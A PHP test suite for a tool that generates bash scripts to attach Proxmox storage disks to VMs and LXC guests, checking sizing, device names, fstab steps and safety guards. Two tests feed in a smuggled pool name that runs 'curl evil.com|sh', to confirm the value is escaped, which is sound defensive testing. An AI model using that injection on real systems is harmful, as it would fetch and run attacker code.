<?php

use App\Enums\DataNature;
use App\Enums\ProxmoxGuestType;
use App\Models\Classification;
use App\Models\DiskLayoutAdvisory;
use App\Models\HostFact;
use App\Models\Server;
use App\Models\StorageItem;
use App\Services\DiskLayout\ScriptGenerator;

it('computes disk size with 1.4x headroom rounded up to nearest 1GB', function (): void {
    // 10 GB × 1.4 = 14 GB exactly (already an integer multiple of 1 GB)
    expect(ScriptGenerator::computeDiskSize(10 * 1024 ** 3))->toBe(14 * 1024 ** 3);

    // 1 GB × 1.4 = 1.4 GB → ceil to 2 GB
    expect(ScriptGenerator::computeDiskSize(1024 ** 3))->toBe(2 * 1024 ** 3);

    // 0 bytes → 0 × 1.4 = 0 → 0 GB
    expect(ScriptGenerator::computeDiskSize(0))->toBe(0);

    // 50 GB × 1.4 = 70 GB → already integer, stays at 70 GB
    expect(ScriptGenerator::computeDiskSize(50 * 1024 ** 3))->toBe(70 * 1024 ** 3);

    // 100 MB × 1.4 = 140 MB → ceil to 1 GB
    expect(ScriptGenerator::computeDiskSize(100 * 1024 ** 2))->toBe(1024 ** 3);
});

it('formats CLI size token correctly (GiB, no space)', function (): void {
    expect(ScriptGenerator::toCliSize(14 * 1024 ** 3))->toBe('14G');
    expect(ScriptGenerator::toCliSize(2 * 1024 ** 3))->toBe('2G');
    expect(ScriptGenerator::toCliSize(1024 ** 3))->toBe('1G');
    expect(ScriptGenerator::toCliSize(1536 * 1024 ** 3))->toBe('1536G');
});

it('derives correct disk device from attach position for VM', function (): void {
    // Using reflection to test private method
    $reflection = new ReflectionClass(ScriptGenerator::class);
    $method = $reflection->getMethod('deriveDiskDevice');

    expect($method->invoke(null, 'VM', 'scsi1'))->toBe('/dev/sdb');
    expect($method->invoke(null, 'VM', 'virtio1'))->toBe('/dev/vdb');
    expect($method->invoke(null, 'VM', 'scsi0'))->toBe('/dev/sda');
    expect($method->invoke(null, 'VM', 'virtio0'))->toBe('/dev/vda');
});

it('derives correct disk device from attach position for LXC', function (): void {
    $reflection = new ReflectionClass(ScriptGenerator::class);
    $method = $reflection->getMethod('deriveDiskDevice');

    expect($method->invoke(null, 'LXC', 'scsi1'))->toBe('/dev/sdb');
    expect($method->invoke(null, 'LXC', 'virtio1'))->toBe('/dev/vdb');
});

it('generates hypervisor script mentioning storage pool and disk size', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    expect($scripts)->toHaveKeys(['hypervisor', 'guest'])
        ->and($scripts['hypervisor'])->toContain('local-zfs')
        ->and($scripts['hypervisor'])->toContain('backup=0')
        ->and($scripts['hypervisor'])->toContain('14 GB')  // human-readable in input doc
        ->and($scripts['hypervisor'])->toContain('14G')     // CLI token in examples
        ->and($scripts['hypervisor'])->toContain('#!/usr/bin/env bash')
        ->and($scripts['hypervisor'])->toContain('grep -o')
        ->and($scripts['hypervisor'])->toContain('Enter the Proxmox VM/LXC ID');
});

it('generates guest script with block device guard, bind-mount, and fstab for VM', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    expect($scripts['guest'])->toContain('/mnt/cache')
        ->and($scripts['guest'])->toContain('mkfs')
        ->and($scripts['guest'])->toContain('rsync')
        ->and($scripts['guest'])->toContain('Restore-safety reminder')
        ->and($scripts['guest'])->toContain('verification-model.md §3')
        ->and($scripts['guest'])->toContain('/var/lib/docker/cache')
        ->and($scripts['guest'])->toContain('/dev/sdb')  // derived device for scsi1
        ->and($scripts['guest'])->toContain('[[ -b')  // block device guard
        ->and($scripts['guest'])->toContain('Type the device name to confirm')  // explicit confirm
        ->and($scripts['guest'])->toContain('findmnt -n -o SOURCE /')  // root device guard
        ->and($scripts['guest'])->toContain('mount --bind')  // bind-mount step
        ->and($scripts['guest'])->toContain('findmnt --target')  // bind-mount verification
        ->and($scripts['guest'])->toContain('blkid -s UUID -o value')  // fstab UUID
        ->and($scripts['guest'])->toContain('/etc/fstab')  // fstab entry
        ->and($scripts['guest'])->toContain('defaults,noatime 0 2');  // fstab options
});

it('replaces all template tokens in generated scripts (no literal __TOKEN__ residue)', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    $tokens = ['__INPUT_DOC__', '__DISK_SIZE__', '__DISK_SIZE_CLI__', '__POOL__', '__GUEST_TYPE__', '__MOUNT_POINT__', '__SOURCE_PATH__', '__DISK__', '__FSTAB_STEP__'];

    foreach (['hypervisor', 'guest'] as $key) {
        foreach ($tokens as $token) {
            expect($scripts[$key])->not->toContain($token);
        }
    }

    // fstab block must carry the real mount point, not the raw token
    expect($scripts['guest'])->toContain('UUID=$UUID /mnt/cache ext4')
        ->and($scripts['guest'])->not->toContain('UUID=$UUID __MOUNT_POINT__ ext4');
});

it('renders real UTF-8 characters, not literal \\u escapes', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    foreach (['hypervisor', 'guest'] as $key) {
        expect($scripts[$key])->not->toMatch('/\\\\u[0-9a-fA-F]{4}/')
            ->and($scripts[$key])->not->toContain("\u{FFFD}");  // no replacement chars
    }

    // Em-dash / section sign should be real glyphs
    expect($scripts['guest'])->toContain('—— Stratum Disk Layout Advisor: Guest Script ——')
        ->and($scripts['guest'])->toContain('verification-model.md §3');
});

it('generates guest script with LXC flag instead of fstab', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::LXC)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::REGENERATABLE,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-lvm');

    expect($scripts['guest'])->toContain('/dev/sdb')
        ->and($scripts['guest'])->toContain('LXC guest detected')
        ->and($scripts['guest'])->toContain('MANUAL STEP REQUIRED')
        ->and($scripts['guest'])->toContain('pct set')
        ->and($scripts['guest'])->not->toContain('tee -a /etc/fstab')  // no fstab entry creation
        ->and($scripts['guest'])->not->toContain('blkid');  // no UUID lookup for fstab
});

it('hypervisor script uses CLI size token in command examples', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'tank');

    expect($scripts['hypervisor'])->toContain('zfs create -V 14G')
        ->and($scripts['hypervisor'])->toContain('lvcreate -L 14G')
        ->and($scripts['hypervisor'])->not->toContain('zfs create -V 14 GB')
        ->and($scripts['hypervisor'])->not->toContain('lvcreate -L 14 GB');
});

it('both scripts end with restore-safety reminder', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'size_bytes' => 5 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    expect($scripts['hypervisor'])->toContain('Restore-safety reminder')
        ->and($scripts['guest'])->toContain('Restore-safety reminder');
});

it('marks hypervisor script as LXC when guest type is LXC', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::LXC)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'size_bytes' => 2 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::REGENERATABLE,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-lvm');

    expect($scripts['hypervisor'])->toContain('LXC')
        ->and($scripts['guest'])->toContain('LXC');
});

it('documents input provenance in script comments', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'name' => 'jellyfin_cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    expect($scripts['hypervisor'])->toContain('Inputs used to generate this script')
        ->and($scripts['hypervisor'])->toContain('jellyfin_cache')
        ->and($scripts['hypervisor'])->toContain('/cache')
        ->and($scripts['hypervisor'])->toContain('storage_item.size_bytes');
});

it('escapes single quotes in storage pool name to prevent shell injection in hypervisor script', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    // Malicious pool name attempting to break out of single quotes
    $maliciousPool = "local-lvm'\\ncurl evil.com|sh'";
    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, $maliciousPool);

    // The pool name should be safely escaped with single quotes in the script
    expect($scripts['hypervisor'])->toContain("'local-lvm'\\''\\ncurl evil.com|sh'\\''")
        ->and($scripts['hypervisor'])->not->toContain("local-lvm'\ncurl evil.com|sh");
});

it('escapes single quotes in storage pool name to prevent shell injection in guest script input doc', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $maliciousPool = "local-lvm'\\ncurl evil.com|sh'";
    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, $maliciousPool);

    // The pool name should be safely escaped in the guest script's input doc as well
    expect($scripts['guest'])->toContain("'local-lvm'\\''\\ncurl evil.com|sh'\\''")
        ->and($scripts['guest'])->not->toContain("local-lvm'\ncurl evil.com|sh");
});

it('accepts valid Proxmox pool names without modification', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $validPools = ['local-zfs', 'local-lvm', 'tank', 'pool_1', 'pool.name', 'pool-name', 'pool/subpool'];

    foreach ($validPools as $pool) {
        $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, $pool);
        expect($scripts['hypervisor'])->toContain("'$pool'")
            ->and($scripts['hypervisor'])->not->toContain("'$pool'\\''"); // no extra escaping for valid chars
    }
});

it('escapes host_path with double quote, dollar sign and space in guest script', function (): void {
    $server = Server::factory()->create();
    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
    ]);

    $rawPath = '/var/lib/docker/my "cache" $dir with space';

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => $rawPath,
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $item->id,
    ]);

    $scripts = ScriptGenerator::generate($advisory, $item, $hostFact, 'local-zfs');

    $escapedPath = "'".$rawPath."'";

    // Every interpolation of host_path in the guest script is escaped.
    expect(substr_count($scripts['guest'], $escapedPath))->toBe(9);
});
